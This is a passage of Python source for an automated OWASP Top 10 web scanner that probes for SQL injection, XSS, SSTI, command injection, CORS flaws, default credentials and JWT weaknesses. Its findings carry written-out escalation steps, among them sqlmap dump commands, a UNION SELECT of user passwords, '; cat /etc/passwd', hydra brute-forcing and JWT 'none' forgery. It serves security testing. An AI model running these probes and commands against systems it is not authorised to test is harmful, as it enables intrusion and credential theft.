            if r and r.status_code not in [301, 302, 307, 308]:
                self.add(
                    owasp_code="A02", category="Cryptographic Failures",
                    severity="MEDIUM", cwe="CWE-319",
                    title="HTTP Not Redirected to HTTPS",
                    description="HTTP requests not automatically redirected.",
                    url=http_url,
                    remediation="Add 301 redirect from HTTP to HTTPS.",
                )

    def _tls(self):
        P.info("Checking TLS configuration …")
        p = urllib.parse.urlparse(self.target)
        if p.scheme != "https":
            return
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((p.hostname, p.port or 443), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=p.hostname) as ssock:
                    cert = ssock.getpeercert()
                    ver  = ssock.version()
                    P.ok(f"TLS {ver} — Cipher: {ssock.cipher()[0]}")
                    if ver in ("TLSv1", "TLSv1.1", "SSLv2", "SSLv3"):
                        self.add(
                            owasp_code="A02", category="Cryptographic Failures",
                            severity="HIGH", cwe="CWE-326",
                            title=f"Weak TLS Version: {ver}",
                            description="Outdated TLS with known vulnerabilities.",
                            evidence=ver, url=self.target,
                            remediation="Enforce TLS 1.2 minimum. Prefer TLS 1.3.",
                        )
                    not_after = cert.get("notAfter", "")
                    if not_after:
                        days = (ssl.cert_time_to_seconds(not_after) - time.time()) / 86400
                        if days < 0:
                            self.add(owasp_code="A02",
                                     category="Cryptographic Failures",
                                     severity="CRITICAL", cwe="CWE-298",
                                     title="TLS Certificate Expired",
                                     description=f"Expired {abs(int(days))} days ago.",
                                     url=self.target,
                                     remediation="Renew certificate immediately.")
                        elif days < 30:
                            self.add(owasp_code="A02",
                                     category="Cryptographic Failures",
                                     severity="MEDIUM", cwe="CWE-298",
                                     title=f"TLS Certificate Expires in {int(days)} Days",
                                     description="Upcoming expiry — renew soon.",
                                     url=self.target,
                                     remediation="Renew TLS certificate.")
        except ssl.SSLCertVerificationError as e:
            self.add(owasp_code="A02", category="Cryptographic Failures",
                     severity="HIGH", cwe="CWE-295",
                     title="Invalid TLS Certificate",
                     description=str(e), url=self.target,
                     remediation="Use certificate from trusted CA.")
        except Exception:
            pass

    def _sensitive_exposure(self):
        P.info("Scanning for sensitive data in responses …")
        patterns = {
            "Password in HTML":  r'(?i)(password|passwd|pwd)\s*[=:]\s*["\']?[^\s"\'<>]{6,}',
            "API Key / Token":   r'(?i)(api[_-]?key|api[_-]?token|access[_-]?token|secret[_-]?key)\s*[=:]\s*["\']?[A-Za-z0-9+/=_\-]{16,}',
            "AWS Access Key":    r'AKIA[0-9A-Z]{16}',
            "Private Key":       r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----',
            "Internal IP":       r'\b(10\.\d+\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.\d+\.\d+|192\.168\.\d+\.\d+)\b',
            "Hardcoded Admin":   r'(?i)(username|user|login)\s*[=:]\s*["\']?(admin|root|administrator)\b',
        }
        for url, body in self.pages.items():
            for name, pat in patterns.items():
                m = re.search(pat, body)
                if m:
                    sev = "CRITICAL" if "Key" in name or "Password" in name else "MEDIUM"
                    self.add(
                        owasp_code="A02", category="Cryptographic Failures",
                        severity=sev, cwe="CWE-312",
                        title=f"Sensitive Data Exposed: {name}",
                        description=f"Found in page body at {url}",
                        url=url, evidence=m.group(0)[:100],
                        remediation="Never expose credentials/keys in HTML output.",
                    )

    def _cookie_flags(self):
        P.info("Checking cookie security attributes …")
        resp = self.base_resp()
        if not resp:
            return
        for c in resp.cookies:
            missing = []
            if not c.secure:        missing.append("Secure")
            if not c.has_nonstandard_attr("HttpOnly"): missing.append("HttpOnly")
            if not c.has_nonstandard_attr("SameSite"): missing.append("SameSite")
            if missing:
                self.add(
                    owasp_code="A02", category="Cryptographic Failures",
                    severity="MEDIUM", cwe="CWE-614",
                    title=f"Cookie '{c.name}' Missing: {', '.join(missing)}",
                    description="Insecure cookie flags — session hijack risk.",
                    url=self.target, evidence=f"Cookie: {c.name}",
                    remediation=f"Set {', '.join(missing)} flags on cookie '{c.name}'.",
                )


# ═══════════════════════════════════════════════════════════════════════
#  A03 — INJECTION (SQLi, XSS, CMDi, SSTI)
# ═══════════════════════════════════════════════════════════════════════

class A03(BaseModule):
    def run(self):
        P.section("A03", "Injection")
        injectable = self._collect_injectable()
        P.info(f"Found {len(injectable)} injectable points → testing all …")
        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
            pool.map(self._test_all, injectable[:30])

    def _collect_injectable(self):
        """Collect all (endpoint, param, type) triples."""
        points = []
        for ep in self.endpoints:
            if ep.method == "GET" and ep.params:
                for p in ep.params:
                    points.append((ep, p))
            elif ep.method == "POST" and ep.form_data:
                for p in ep.form_data:
                    # Skip CSRF tokens
                    if any(kw in p.lower() for kw in ["csrf", "token", "_token", "nonce"]):
                        continue
                    points.append((ep, p))
        return points

    def _baseline(self, ep: Endpoint, param: str):
        return self._do(ep, param, "normalvalue123")

    def _test_all(self, args):
        ep, param = args
        base = self._baseline(ep, param)
        self._sqli(ep, param, base)
        self._xss(ep, param, base)
        self._cmdi(ep, param, base)

    # ── SQL Injection ─────────────────────────────────────────────────
    def _sqli(self, ep, param, base):
        for payload in SQLI_PAYLOADS:
            if "SLEEP" in payload or "WAITFOR" in payload or "pg_sleep" in payload:
                # Time-based
                t = time.time()
                resp = self._do(ep, param, payload)
                elapsed = time.time() - t
                if elapsed >= 3 and resp:
                    self.add(
                        owasp_code="A03", category="Injection",
                        severity="CRITICAL", cwe="CWE-89",
                        title="SQL Injection — Time-Based Blind",
                        description=f"Parameter '{param}' caused {elapsed:.1f}s delay.",
                        url=ep.url, parameter=param, payload=payload,
                        evidence=f"Response delayed {elapsed:.1f}s",
                        remediation="Use parameterized queries / prepared statements.",
                        curl_cmd=self._curl(ep, param, payload),
                        steps=(f"1. Locate parameter '{param}' at {ep.url}\n"
                               f"2. Inject: {payload}\n3. Response delay ≥3s confirms blind SQLi\n"
                               f"4. Use sqlmap: sqlmap -u '{ep.url}' --data='{param}={payload}' --batch --dump"),
                    )
                    return
            else:
                resp = self._do(ep, param, payload)
                if not resp:
                    continue

                # Error-based
                for sig in SQLI_ERRORS:
                    if re.search(sig, resp.text, re.IGNORECASE):
                        snippet = re.search(sig, resp.text, re.I).group(0)
                        self.add(
                            owasp_code="A03", category="Injection",
                            severity="CRITICAL", cwe="CWE-89",
                            title="SQL Injection — Error-Based",
                            description=f"SQL error triggered in parameter '{param}'.",
                            url=ep.url, parameter=param, payload=payload,
                            evidence=snippet[:200],
                            remediation="Use parameterized queries / prepared statements.",
                            curl_cmd=self._curl(ep, param, payload),
                            steps=(f"1. Find input '{param}' at {ep.url}\n"
                                   f"2. Inject: {payload}\n3. SQL error visible in response\n"
                                   f"4. Escalate: ' UNION SELECT username,password FROM users--"),
                        )
                        return

                # Boolean-based (size diff)
                if base and payload in ("' AND 1=1--", "' AND 1=2--"):
                    diff = abs(len(resp.text) - len(base.text))
                    if diff > 150:
                        self.add(
                            owasp_code="A03", category="Injection",
                            severity="HIGH", cwe="CWE-89",
                            title="SQL Injection — Boolean-Based Blind",
                            description=f"Parameter '{param}' gives {diff}B difference with boolean payloads.",
                            url=ep.url, parameter=param, payload=payload,
                            evidence=f"Baseline: {len(base.text)}B | Modified: {len(resp.text)}B",
                            remediation="Use parameterized queries.",
                            curl_cmd=self._curl(ep, param, payload),
                            steps=(f"1. Baseline request at {ep.url} with {param}=normal\n"
                                   f"2. Inject: {payload} → notice response size change\n"
                                   f"3. Enumerate with: sqlmap -u '{ep.url}' --batch --dbs"),
                        )
                        return

                # Login bypass detection
                if payload in ("' OR '1'='1", "' OR 1=1--", "admin'--"):
                    if resp.status_code in [200] and base:
                        if Differ.keyword_appears(
                                resp, ["dashboard", "logout", "welcome",
                                       "profile", "admin", "flag"]):
                            self.add(
                                owasp_code="A03", category="Injection",
                                severity="CRITICAL", cwe="CWE-89",
                                title="SQL Injection — Login Bypass",
                                description=f"Login bypassed via SQLi in parameter '{param}'.",
                                url=ep.url, parameter=param, payload=payload,
                                evidence="Redirected/authenticated session after injection",
                                remediation="Use parameterized queries. Hash passwords with bcrypt.",
                                curl_cmd=self._curl(ep, param, payload),
                                steps=(f"1. Go to login at {ep.url}\n"
                                       f"2. Enter username: {payload}\n"
                                       f"3. Enter any password\n"
                                       f"4. Should be logged in as admin"),
                            )
                            return

    # ── XSS ──────────────────────────────────────────────────────────
    def _xss(self, ep, param, base):
        for payload in XSS_PAYLOADS[:8]:
            resp = self._do(ep, param, payload)
            if not resp:
                continue

            # Raw reflection
            if Differ.payload_reflected_raw(resp, payload):
                is_ssti = payload in ("{{7*7}}", "${7*7}") and "49" in resp.text
                if is_ssti:
                    self.add(
                        owasp_code="A03", category="Injection",
                        severity="CRITICAL", cwe="CWE-94",
                        title="Server-Side Template Injection (SSTI)",
                        description=f"Template expression evaluated in '{param}'.",
                        url=ep.url, parameter=param, payload=payload,
                        evidence="{{7*7}} evaluated to 49",
                        remediation="Never render user input as templates. Use sandboxed engines.",
                        curl_cmd=self._curl(ep, param, payload),
                        steps=(f"1. Inject {payload} into {param} at {ep.url}\n"
                               f"2. If 49 appears in response → SSTI confirmed\n"
                               f"3. Escalate: {{{{''.__class__.__mro__[1].__subclasses__()}}}}"),
                    )
                    return

                csp = resp.headers.get("Content-Security-Policy", "")
                sev = "MEDIUM" if csp else "HIGH"
                self.add(
                    owasp_code="A03", category="Injection",
                    severity=sev, cwe="CWE-79",
                    title=f"Reflected XSS {'(CSP present)' if csp else ''}",
                    description=f"Payload reflected unencoded in '{param}'.",
                    url=ep.url, parameter=param, payload=payload,
                    evidence=f"Payload found verbatim in response body",
                    remediation="Output-encode all user input. Implement strict CSP.",
                    curl_cmd=self._curl(ep, param, payload),
                    steps=(f"1. Navigate to {ep.url}\n"
                           f"2. Set {param}={payload}\n"
                           f"3. Payload executes in browser → XSS confirmed\n"
                           f"4. For CTF: steal admin cookie or submit flag via JS"),
                )
                return

    # ── Command Injection ─────────────────────────────────────────────
    def _cmdi(self, ep, param, base):
        indicators = ["uid=", "root:", "gid=", "daemon", "/bin/bash",
                      "bin/sh", "system32"]
        for payload in CMDI_PAYLOADS:
            sleep_test = "sleep" in payload
            t = time.time()
            resp = self._do(ep, param, payload)
            elapsed = time.time() - t
            if not resp:
                continue
            if sleep_test and elapsed >= 3:
                self.add(
                    owasp_code="A03", category="Injection",
                    severity="CRITICAL", cwe="CWE-78",
                    title="OS Command Injection — Time-Based",
                    description=f"Parameter '{param}' caused {elapsed:.1f}s OS delay.",
                    url=ep.url, parameter=param, payload=payload,
                    evidence=f"Sleep delay: {elapsed:.1f}s",
                    remediation="Never pass user input to shell. Use subprocess with arg list.",
                    curl_cmd=self._curl(ep, param, payload),
                    steps=(f"1. Inject '{payload}' into {param} at {ep.url}\n"
                           f"2. Delay ≥3s confirms CMDi\n"
                           f"3. Escalate: inject '; cat /etc/passwd' to read files"),
                )
                return
            for ind in indicators:
                if ind in resp.text:
                    self.add(
                        owasp_code="A03", category="Injection",
                        severity="CRITICAL", cwe="CWE-78",
                        title="OS Command Injection",
                        description=f"Command output in response for '{param}'.",
                        url=ep.url, parameter=param, payload=payload,
                        evidence=resp.text[:200],
                        remediation="Never pass user input to shell.",
                        curl_cmd=self._curl(ep, param, payload),
                        steps=(f"1. Inject '{payload}' into {param}\n"
                               f"2. Command output visible in response\n"
                               f"3. CTF: inject '; cat flag.txt' or '; find / -name flag*'"),
                    )
                    return

    def _curl(self, ep, param, payload):
        enc = urllib.parse.quote(payload)
        if ep.method == "POST":
            data = "&".join(f"{k}={urllib.parse.quote(str(v))}"
                            for k, v in ep.form_data.items())
            data = re.sub(rf'{param}=[^&]*', f'{param}={enc}', data)
            return f"curl -X POST '{ep.url}' -d '{data}'"
        return f"curl '{ep.url}?{param}={enc}'"


# ═══════════════════════════════════════════════════════════════════════
#  A04 — INSECURE DESIGN
# ═══════════════════════════════════════════════════════════════════════

class A04(BaseModule):
    def run(self):
        P.section("A04", "Insecure Design")
        self._password_reset_logic()
        self._rate_limiting()
        self._mass_assignment()
        self._debug_endpoints()

    def _password_reset_logic(self):
        P.info("Testing password reset / forgot password logic …")
        reset_paths = ["/forget", "/forgot", "/forgot-password",
                       "/reset-password", "/password/reset",
                       "/account/forgot", "/auth/reset",
                       "/users/password/new", "/reset", "/recover"]

        for path in reset_paths:
            url = self.url(path)
            resp = self.http.get(url, timeout=6)
            if not resp or resp.status_code not in [200, 405]:
                continue

            P.ok(f"Reset endpoint found: {path}")
            soup = BeautifulSoup(resp.text, "html.parser")
            form = soup.find("form")
            if not form:
                # Even if no form, the endpoint exists
                self.add(
                    owasp_code="A04", category="Insecure Design",
                    severity="INFO", cwe="CWE-640",
                    title=f"Password Reset Endpoint Exists: {path}",
                    description="Reset flow should be thoroughly tested manually.",
                    url=url,
                    remediation="Ensure tokens are random, short-lived, and single-use.",
                    steps=(f"1. Visit {url}\n2. Enter valid and invalid emails\n"
                           f"3. Compare responses for user enumeration\n"
                           f"4. Check if token is exposed in URL or response"),
                )
                continue

            base_data = {i.get("name", ""): i.get("value", "")
                         for i in form.find_all("input") if i.get("name")}

            # Test 1: User enumeration via response difference
            r_valid = self._post_reset(url, base_data,
                                        "admin@" + urllib.parse.urlparse(self.target).netloc)
            r_invalid = self._post_reset(url, base_data,
                                          "noexist_xyz_12345@notreal.invalid")

            if r_valid and r_invalid:
                diff = abs(len(r_valid.text) - len(r_invalid.text))
                if diff > 20 or r_valid.status_code != r_invalid.status_code:
                    self.add(
                        owasp_code="A04", category="Insecure Design",
                        severity="MEDIUM", cwe="CWE-640",
                        title="User Enumeration via Password Reset",
                        description="Different responses for valid vs invalid email.",
                        url=url,
                        evidence=f"Valid: {len(r_valid.text)}B, Invalid: {len(r_invalid.text)}B",
                        remediation="Return identical response regardless of email validity.",
                        curl_cmd=(f"curl -X POST '{url}' -d 'email=admin@example.com'\n"
                                  f"curl -X POST '{url}' -d 'email=noexist@invalid.com'"),
                        steps=(f"1. POST to {url} with valid email\n"
                               f"2. POST with invalid email\n3. Compare response size/content\n"
                               f"4. Difference reveals valid users → enumerate"),
                    )

            # Test 2: Token in response / redirect URL
            if r_valid:
                token_patterns = [r'token=[A-Za-z0-9+/=_\-]{10,}',
                                   r'code=[A-Za-z0-9]{6,}',
                                   r'reset_key=[A-Za-z0-9]+']
                for pat in token_patterns:
                    m = re.search(pat, r_valid.text)
                    if m:
                        self.add(
                            owasp_code="A04", category="Insecure Design",
                            severity="HIGH", cwe="CWE-640",
                            title="Password Reset Token Exposed in Response",
                            description="Reset token visible in HTTP response body.",
                            url=url, evidence=m.group(0)[:80],
                            remediation="Send reset link only via email. Never expose in response.",
                            steps=(f"1. POST to {url} with any email\n"
                                   f"2. Token visible in response: {m.group(0)[:50]}\n"
                                   f"3. Use token to reset any account's password"),
                        )

    def _post_reset(self, url, base_data, email):
        data = dict(base_data)
        for field in ["email", "Email", "user_email", "username", "user"]:
            if field in data or not data:
                data[field] = email
        return self.http.post(url, data=data, timeout=6)

    def _rate_limiting(self):
        P.info("Testing rate limiting on login endpoints …")
        login_paths = ["/login", "/signin", "/auth/login",
                       "/user/login", "/api/login", "/wp-login.php"]
        for path in login_paths:
            url = self.url(path)
            r = self.http.get(url, timeout=5)
            if not r or r.status_code not in [200, 405]:
                continue

            statuses = []
            for i in range(20):
                r2 = self.http.post(url, data={"username": "admin",
                                                "password": f"wrongpass{i}"})
                if r2:
                    statuses.append(r2.status_code)

            rate_limited = any(s == 429 for s in statuses)
            blocked      = any(s == 403 for s in statuses[-5:])

            if not rate_limited and not blocked:
                self.add(
                    owasp_code="A04", category="Insecure Design",
                    severity="MEDIUM", cwe="CWE-307",
                    title="No Brute-Force Protection on Login",
                    description="20 rapid login attempts without lockout or rate limit.",
                    url=url,
                    evidence=f"All {len(statuses)} attempts returned: {set(statuses)}",
                    remediation="Implement account lockout, CAPTCHA, or 429 rate limiting.",
                    curl_cmd=f"for i in $(seq 1 20); do curl -X POST '{url}' -d 'username=admin&password=wrong$i'; done",
                    steps=(f"1. Send 20+ wrong password attempts to {url}\n"
                           f"2. No lockout/429 = brute-force possible\n"
                           f"3. Use hydra: hydra -l admin -P rockyou.txt '{url}' http-post-form"),
                )
            break

    def _mass_assignment(self):
        P.info("Testing mass assignment …")
        reg_paths = ["/register", "/signup", "/api/users",
                     "/api/register", "/users/create", "/api/v1/users"]
        priv_fields = {"role": "admin", "isAdmin": "true",
                        "admin": "true", "is_superuser": "true",
                        "privilege": "99"}
        for path in reg_paths:
            url = self.url(path)
            ts = str(int(time.time()))
            data = {"username": f"test_{ts}", "password": "Test1234!",
                    "email": f"test_{ts}@test.com"}
            data.update(priv_fields)
            resp = self.http.post(url, json=data, timeout=6)
            if resp and resp.status_code in [200, 201]:
                if any(v in resp.text for v in ["admin", "superuser", "true"]):
                    self.add(
                        owasp_code="A04", category="Insecure Design",
                        severity="HIGH", cwe="CWE-915",
                        title="Mass Assignment Vulnerability",
                        description="Privileged fields accepted at registration.",
                        url=url, payload=str(priv_fields),
                        evidence=resp.text[:200],
                        remediation="Use DTOs/allowlist. Block mass binding of privileged fields.",
                        curl_cmd=(f"curl -X POST '{url}' -H 'Content-Type: application/json' "
                                  f"-d '{{\"username\":\"x\",\"password\":\"x\",\"role\":\"admin\"}}'"),
                        steps=(f"1. POST to {url} with role:admin in JSON body\n"
                               f"2. If account created with admin role → mass assignment\n"
                               f"3. Login with new account to access admin features"),
                    )
                    break

    def _debug_endpoints(self):
        P.info("Checking debug / development endpoints …")
        debug_paths = [
            "/debug", "/console", "/actuator", "/actuator/env",
            "/actuator/mappings", "/actuator/beans", "/actuator/health",
            "/trace", "/env", "/_debug", "/.well-known/security.txt",
            "/api/debug", "/dev", "/status", "/health", "/metrics",
            "/phperror", "/laravel.log", "/storage/logs/laravel.log",
        ]
        for path in debug_paths:
            r = self.http.get(self.url(path), timeout=5)
            if r and r.status_code == 200 and len(r.text) > 80:
                sev = "HIGH" if "actuator" in path or "env" in path else "MEDIUM"
                self.add(
                    owasp_code="A04", category="Insecure Design",
                    severity=sev, cwe="CWE-489",
                    title=f"Debug Endpoint Exposed: {path}",
                    description="Debug/monitoring endpoint accessible in production.",
                    url=self.url(path),
                    evidence=f"HTTP 200 — {len(r.text)} bytes",
                    remediation="Disable all debug endpoints in production.",
                    curl_cmd=f"curl -i {self.url(path)}",
                )


# ═══════════════════════════════════════════════════════════════════════
#  A05 — SECURITY MISCONFIGURATION
# ═══════════════════════════════════════════════════════════════════════

class A05(BaseModule):
    def run(self):
        P.section("A05", "Security Misconfiguration")
        with concurrent.futures.ThreadPoolExecutor(max_workers=4) as pool:
            pool.submit(self._headers)
            pool.submit(self._sensitive_files_parallel)
            pool.submit(self._cors)
            pool.submit(self._http_methods)
        self._directory_listing()
        self._info_disclosure()

    def _headers(self):
        P.info("Checking HTTP security headers …")
        r = self.base_resp()
        if not r:
            return
        for hdr, desc in SEC_HEADERS.items():
            if hdr not in r.headers:
                sev = "MEDIUM" if hdr in ["Content-Security-Policy",
                                            "Strict-Transport-Security"] else "LOW"
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity=sev, cwe="CWE-16",
                    title=f"Missing Security Header: {hdr}",
                    description=desc, url=self.target,
                    remediation=f"Add '{hdr}' response header on all pages.",
                )

    def _sensitive_files_parallel(self):
        P.info(f"Probing {len(SENSITIVE_FILES)} sensitive file paths …")
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as pool:
            fm = {pool.submit(self.http.get, self.url(p),
                               None, None, False, 6): p
                  for p in SENSITIVE_FILES}
            for fut in concurrent.futures.as_completed(fm):
                path = fm[fut]
                r = fut.result()
                if not r or r.status_code != 200 or len(r.text) < 30:
                    continue
                sensitive_kw = ["password", "secret", "key", "token",
                                 "db_", "database", "root", "git", "private",
                                 "allow", "disallow", "api"]
                if any(kw in r.text.lower() for kw in sensitive_kw):
                    sev = "CRITICAL" if any(s in path for s in
                          [".env", ".git", "id_rsa", "config", "secret"]) else "HIGH"
                    self.add(
                        owasp_code="A05", category="Security Misconfiguration",
                        severity=sev, cwe="CWE-538",
                        title=f"Sensitive File Exposed: {path}",
                        description=f"File accessible and contains sensitive keywords.",
                        url=self.url(path), evidence=r.text[:250],
                        remediation="Block access via webserver config. Move files outside webroot.",
                        curl_cmd=f"curl {self.url(path)}",
                        steps=(f"1. Access {self.url(path)}\n"
                               f"2. Read credentials/keys from file\n"
                               f"3. Use credentials to access database or admin panel"),
                    )

    def _cors(self):
        P.info("Testing CORS misconfiguration …")
        hostname = urllib.parse.urlparse(self.target).hostname or ""
        origins = ["https://evil.com", "null",
                   f"https://{hostname}.evil.com",
                   "https://evil." + hostname]
        for origin in origins:
            r = self.http.get(self.target,
                               headers={"Origin": origin}, timeout=6)
            if not r:
                continue
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "")
            if acao in (origin, "*"):
                sev = "CRITICAL" if acac.lower() == "true" and acao != "*" else "HIGH"
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity=sev, cwe="CWE-942",
                    title=f"CORS Misconfiguration — Reflects '{origin}'",
                    description="Server blindly echoes Origin in ACAO header.",
                    url=self.target, parameter=f"Origin: {origin}",
                    evidence=f"ACAO: {acao}  ACAC: {acac}",
                    remediation="Use explicit CORS allowlist. Never reflect Origin blindly.",
                    curl_cmd=f"curl -H 'Origin: {origin}' -I {self.target}",
                    steps=(f"1. Send: Origin: {origin} header\n"
                           f"2. Response: Access-Control-Allow-Origin: {acao}\n"
                           f"3. With ACAC: true → can steal authenticated data cross-origin"),
                )
                break

    def _http_methods(self):
        P.info("Checking dangerous HTTP methods …")
        for method in ["TRACE", "PUT", "DELETE", "PATCH", "OPTIONS", "CONNECT"]:
            r = self.http.request(method, self.target, timeout=5)
            if r and r.status_code in [200, 201, 204]:
                sev = "HIGH" if method in ["PUT", "DELETE"] else "MEDIUM"
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity=sev, cwe="CWE-16",
                    title=f"Dangerous HTTP Method Enabled: {method}",
                    description=f"{method} returned {r.status_code}.",
                    url=self.target,
                    remediation=f"Disable {method} unless explicitly needed.",
                    curl_cmd=f"curl -X {method} -I {self.target}",
                )

    def _directory_listing(self):
        P.info("Checking directory listing …")
        dirs = ["/uploads/", "/files/", "/assets/", "/static/",
                "/images/", "/backup/", "/logs/", "/tmp/", "/data/"]
        for d in dirs:
            r = self.http.get(self.url(d), timeout=5)
            if (r and r.status_code == 200 and
                    ("Index of" in r.text or "directory listing" in r.text.lower())):
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity="MEDIUM", cwe="CWE-548",
                    title=f"Directory Listing Enabled: {d}",
                    description="Web server exposes directory contents.",
                    url=self.url(d),
                    remediation="Disable listing (Options -Indexes in Apache).",
                    curl_cmd=f"curl {self.url(d)}",
                )

    def _info_disclosure(self):
        P.info("Checking server banner disclosure …")
        r = self.base_resp()
        if not r:
            return
        for hdr in ["Server", "X-Powered-By", "X-AspNet-Version",
                    "X-Generator", "X-Runtime", "X-Django-Version"]:
            val = r.headers.get(hdr)
            if val:
                self.add(
                    owasp_code="A05", category="Security Misconfiguration",
                    severity="LOW", cwe="CWE-200",
                    title=f"Server Banner Disclosure: {hdr}: {val}",
                    description="Technology version revealed in HTTP header.",
                    url=self.target, evidence=f"{hdr}: {val}",
                    remediation=f"Remove or sanitize '{hdr}' header.",
                )


# ═══════════════════════════════════════════════════════════════════════
#  A06 — VULNERABLE COMPONENTS
# ═══════════════════════════════════════════════════════════════════════

class A06(BaseModule):
    VULN_SERVERS = {
        "Apache/2.4.49": ("CVE-2021-41773", "Path Traversal + RCE", "CRITICAL"),
        "Apache/2.4.50": ("CVE-2021-42013", "Path Traversal + RCE", "CRITICAL"),
        "nginx/1.14":    ("CVE-2021-23017", "1-byte heap overflow", "HIGH"),
        "PHP/5":         ("Multiple",       "PHP 5.x EOL — many unpatched CVEs", "HIGH"),
        "PHP/7.0":       ("Multiple",       "PHP 7.0 EOL", "MEDIUM"),
        "PHP/7.1":       ("Multiple",       "PHP 7.1 EOL", "MEDIUM"),
        "PHP/7.2":       ("Multiple",       "PHP 7.2 EOL", "MEDIUM"),
        "OpenSSL/1.0":   ("Multiple",       "OpenSSL 1.0 EOL", "HIGH"),
    }
    VULN_JS = {
        r'jquery[/\-](1\.[0-9]\.|2\.[0-2]\.)': ("CVE-2019-11358", "jQuery prototype pollution", "MEDIUM"),
        r'jquery[/\-](1\.[0-9]\.)':             ("CVE-2020-11022", "jQuery XSS via html()", "HIGH"),
        r'angular[/\-](1\.[0-5]\.)':            ("CVE-2019-14863", "AngularJS XSS", "HIGH"),
        r'bootstrap[/\-](2\.|3\.[0-3]\.)':      ("CVE-2018-14041", "Bootstrap XSS", "MEDIUM"),
        r'lodash[/\-](4\.[01][0-9]\.)':         ("CVE-2021-23337", "Lodash command injection", "HIGH"),
        r'moment[/\-](2\.[12][0-9]\.)':         ("CVE-2022-24785", "Moment.js path traversal", "HIGH"),
    }

    def run(self):
        P.section("A06", "Vulnerable & Outdated Components")
        r = self.base_resp()
        if not r:
            return
        server = (r.headers.get("Server", "") +
                  r.headers.get("X-Powered-By", ""))
        for sig, (cve, desc, sev) in self.VULN_SERVERS.items():
            if sig.lower() in server.lower():
                self.add(owasp_code="A06", category="Vulnerable Components",
                         severity=sev, cwe="CWE-1104",
                         title=f"Vulnerable Server Component: {sig}",
                         description=f"{cve} — {desc}",
                         url=self.target, evidence=f"Server: {server}",
                         remediation="Update to latest stable version immediately.")

        soup = BeautifulSoup(r.text, "html.parser")
        scripts = " ".join(s.get("src", "")
                           for s in soup.find_all("script", src=True))
        combined = scripts + " " + r.text[:8000]
        for pat, (cve, desc, sev) in self.VULN_JS.items():
            m = re.search(pat, combined, re.IGNORECASE)
            if m:
                self.add(owasp_code="A06", category="Vulnerable Components",
                         severity=sev, cwe="CWE-1104",
                         title=f"Vulnerable JS Library: {desc}",
                         description=f"{cve}: {desc}",
                         url=self.target, evidence=m.group(0),
                         remediation="Update library to latest patched version.")
        P.info("Component scan complete.")


# ═══════════════════════════════════════════════════════════════════════
#  A07 — AUTHENTICATION FAILURES
# ═══════════════════════════════════════════════════════════════════════

class A07(BaseModule):
    def run(self):
        P.section("A07", "Identification & Authentication Failures")
        self._default_creds()
        self._jwt_analysis()
        self._session_quality()
        self._user_enumeration()
        self._session_fixation()

    def _default_creds(self):
        P.info("Testing default credentials on all login forms …")
        login_eps = [ep for ep in self.endpoints
                     if ep.ep_type == "form" and ep.method == "POST"
                     and any(kw in ep.url.lower()
                             for kw in ["login", "signin", "auth", "session"])]
        if not login_eps:
            # Try common paths
            for path in ["/login", "/signin", "/wp-login.php", "/admin"]:
                r = self.http.get(self.url(path), timeout=5)
                if r and r.status_code == 200:
                    soup = BeautifulSoup(r.text, "html.parser")
                    form = soup.find("form")
                    if form:
                        data = {i.get("name", ""): i.get("value", "")
                                for i in form.find_all("input") if i.get("name")}
                        ep = Endpoint(self.url(path), "POST",
                                      form_data=data, ep_type="form")
                        login_eps.append(ep)
                        break

        for ep in login_eps[:3]:
            user_f = pass_f = None
            for name in ep.form_data:
                nl = name.lower()
                if any(k in nl for k in ["user", "email", "login", "name"]):
                    user_f = name
                if any(k in nl for k in ["pass", "pwd", "password"]):
                    pass_f = name
            if not user_f or not pass_f:
                continue

            for (user, pw) in DEFAULT_CREDS:
                data = dict(ep.form_data)
                data[user_f] = user
                data[pass_f] = pw
                r = self.http.post(ep.url, data=data, timeout=6)
                if not r:
                    continue
                success = (r.status_code in [302, 301] or
                           any(kw in r.text.lower()
                               for kw in ["dashboard", "logout", "welcome",
                                          "profile", "admin panel", "flag"]))
                if success:
                    self.add(
                        owasp_code="A07", category="Auth Failures",
                        severity="CRITICAL", cwe="CWE-521",
                        title=f"Default Credentials Work: {user}:{pw}",
                        description="Authentication bypassed with default credentials.",
                        url=ep.url, payload=f"{user}:{pw}",
                        remediation="Change all default credentials immediately.",
                        curl_cmd=(f"curl -X POST '{ep.url}' "
                                  f"-d '{user_f}={user}&{pass_f}={pw}'"),
                        steps=(f"1. Go to {ep.url}\n"
                               f"2. Enter {user_f}={user}, {pass_f}={pw}\n"
                               f"3. Access granted → collect flag from dashboard"),
                    )
                    return

    def _jwt_analysis(self):
        P.info("Analysing JWT tokens …")
        r = self.base_resp()
        if not r:
            return
        tokens = []
        for c in r.cookies:
            if c.value.count(".") == 2:
                tokens.append(("Cookie:" + c.name, c.value))
        auth = r.headers.get("Authorization", "")
        if auth.startswith("Bearer ") and auth.count(".") == 2:
            tokens.append(("Authorization", auth.replace("Bearer ", "")))

        for (src, token) in tokens:
            try:
                parts = token.split(".")
                header  = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
                payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
                alg = header.get("alg", "").lower()

                self.add(owasp_code="A07", category="Auth Failures",
                         severity="INFO", cwe="CWE-287",
                         title=f"JWT Found — {src}",
                         description="JWT token present; algorithm and claims noted.",
                         url=self.target,
                         evidence=f"alg={header.get('alg')} | claims={list(payload.keys())}",
                         remediation="Verify signature server-side. Reject 'none' algorithm.",
                         steps="1. Decode at jwt.io\n2. Modify claims\n3. Try 'none' algorithm\n4. Try weak secret")

                if alg in ["none", "null", ""]:
                    self.add(owasp_code="A07", category="Auth Failures",
                             severity="CRITICAL", cwe="CWE-347",
                             title="JWT Algorithm 'none' — Signature Bypass",
                             description="No signature required — forge any token.",
                             url=self.target, evidence=str(header),
                             remediation="Reject JWTs with 'none' alg. Enforce algorithm server-side.",
                             steps=("1. Copy JWT\n2. Decode header to JSON\n"
                                    "3. Set alg to 'none'\n4. Set payload claims (admin:true)\n"
